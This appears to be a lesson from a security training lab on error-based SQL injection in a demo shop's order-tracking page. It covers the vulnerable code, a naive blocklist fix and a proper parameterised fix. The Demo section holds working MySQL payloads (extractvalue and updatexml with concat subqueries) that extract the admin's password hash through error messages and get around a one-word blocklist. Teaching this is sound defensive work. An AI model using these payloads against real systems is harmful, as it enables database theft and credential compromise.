---
id: sqli-error-based
category: A03
vulnerability: SQL injection
title: Reading data from an error message
target: shop
entry: track
modes: vulnerable, naive, fixed
order: 20
cwe: CWE-89
severity: 4
severity_reason: Reads the database, one error message at a time
guide-1-field: order
guide-1-submit: default
guide-2-field: order
guide-2-submit: default
guide-3-field: order
guide-3-submit: default
guide-5-field: order
guide-5-submit: default
guide-6-field: order
guide-6-submit: default
guide-4-field: order
guide-4-submit: default
guide-1-why: The order number is pasted into the query unquoted. `extractvalue` fails on `~` as an XPath, and MySQL's error message quotes that text, now carrying `version()`; the page prints the error as it is.
guide-2-why: The same trick with a subquery: the error now carries the admin's username and password hash, joined with `concat`. MySQL shows at most 32 characters of it.
guide-3-why: `substring(password_hash, 26)` asks for the hash from character 26 on, so the part the first error cut off fits inside the 32 characters MySQL shows.
guide-4-why: The naive fix refuses input with the word `extractvalue` in it: "Your input contains forbidden words." The query never runs.
guide-5-why: The naive fix blocks the word `extractvalue`. `updatexml` fails on an invalid XPath the same way and quotes it in the error, so the same hash comes out.
guide-6-why: Fixed accepts only five digits and binds the number as a parameter, so the payload never reaches the database and no error is shown.
summary-vulnerability: The order lookup pastes `order` into its SQL as a bare number, and the page prints the database's error message unchanged.
summary-exploit: `extractvalue(1, concat(0x7e, …))` puts the MySQL version and the admin's password hash into the error the page prints.
summary-fix: The order number must be five digits and is bound as a parameter, and a database error is logged, never shown.
guide-1-highlight: ~8.4.
guide-2-highlight: admin:fa19d0b2cf866d5eb316667e6
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
source: shop/src/variants/sqli-error-based
---

## What

The Nordvik shop has a **Track order** page: you type an order number and it shows the order's
status. Behind it is one SQL query, and the order number is pasted into it.

Someone also decided that when the query fails, the page should print the database's error message,
"to help support". That is the second mistake. The page never shows the rows of an injected query,
but the *error text* can be made to contain anything the database can read. This is **error-based
SQL injection**: you make MySQL fail on purpose, and the message carries the data out.

## Demo

**1. Vulnerable.** A normal lookup first: type `10014` in *Order number* and press Track. You get
"Order #10014 · Shipped · 2 items · 568 SEK". Now ask MySQL for something it can't parse as XPath.
Type this instead:

```victim
10014 AND extractvalue(1, concat(0x7e, version()))
```

The page prints "We couldn't look up that order: XPATH syntax error: '~8.4.…'". The database
version is inside the error. Now ask for something worth stealing, the admin's username and password hash:

```victim
10014 AND extractvalue(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')))
```

The error now holds `~admin:fa19d0b2cf866d5eb316667e6`. That is the start of the hash: MySQL shows
**at most 32 characters** of the value. Ask for the rest, from character 26 on:

```victim
10014 AND extractvalue(1, concat(0x7e, (SELECT substring(password_hash, 26) FROM users WHERE role = 'admin')))
```

`~1745a6e`: the last seven characters. Put the two halves together (the `~` is only a marker) and you
have the whole MD5 hash, `fa19d0b2cf866d5eb316667e61745a6e`. The trace strip below shows each query the shop ran.

**2. Naive fix.** Switch to *Naive fix* (press `2`) and try the payload again:

```victim
10014 AND extractvalue(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')))
```

"Your input contains forbidden words." Someone blocked `extractvalue`. MySQL has a twin function that
does the same:

```victim
10014 AND updatexml(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')), 1)
```

The same hash, in the same kind of error.

**3. Fixed.** Switch to *Fixed* (press `3`) and try the payload again:

```victim
10014 AND updatexml(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')), 1)
```

"Order numbers have five digits.", and no database error appears. `10014` still shows the order.

## Why

This is the line in `vulnerable.ts` that builds the query:

```ts
const sql = `SELECT id, placed_at, status, items, total_sek FROM orders WHERE 10000 + id = ${order}`;
```

`order` is the raw query-string value. With `10014 AND extractvalue(1, concat(0x7e, version()))`,
the database receives:

```sql
SELECT id, placed_at, status, items, total_sek FROM orders WHERE 10000 + id = 10014 AND extractvalue(1, concat(0x7e, version()))
```

- There are no quotes to break out of: a number is not quoted, so the payload simply continues the
  `WHERE` clause. Escaping quotes would not have helped.
- `extractvalue(xml, xpath)` raises an error when the XPath is not valid. `0x7e` is `~`, which is
  never valid in an XPath, so the error message includes everything from the `~` on.
- `concat(0x7e, <any expression>)` puts the result of a subquery right into that message.
- MySQL cuts the shown part at 32 characters. A 32-character hash plus the `~` and `admin:` does not fit, so
  the attacker reads it in pieces with `substring(…)`.

The page prints `err.message` unchanged. That is what turns a failed query into a way to read the
database. Even without it, the injection would still be there, only harder to use.

## Fix

Three changes, in `fixed.ts`:

```ts
if (!/^\d{5}$/.test(order)) return { kind: "error", shown: "Order numbers have five digits." };
const SQL = "SELECT id, placed_at, status, items, total_sek FROM orders WHERE id = ?";
const params = [Number(order) - 10000];
const [rows] = await db.execute(SQL, params);
// on an error: log it (the trace note) and show a generic message
```

- **Validate the shape.** An order number is five digits. Anything else is refused before it reaches
  the database.
- **Bind the value.** `db.execute` sends the query text and the number separately, so no input can
  change the query.
- **Never show database errors.** Log them for the people who run the shop, and show the visitor
  a short, generic message. The error text describes your schema and your data.

**Why the naive fix failed.** It blocks the word `extractvalue` and still concatenates:

- `updatexml(…)` raises the same kind of error, and so do `exp(~(SELECT …))` and the GTID functions
  (`gtid_subset`) on other MySQL versions. A blocklist of one function name never finishes;
- the check is on the text, and SQL has many ways to write the same thing;
- the errors are still on the page, so every new function is a new leak.

Parameters remove the reason the attack worked; hiding errors removes the way out for what is left.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Never build SQL by concatenating input, **numbers included**: an unquoted number has no quote to
  escape, but it still takes any SQL after it. Bind it, or convert it to a number first.
- Never print database errors to users. They help an attacker, not support. Log them.
- A blocklist of function names is not a fix: `updatexml`, `exp` and the GTID functions do the same
  job as `extractvalue`.
- Weakness: [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html).
- Further reading: the [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).
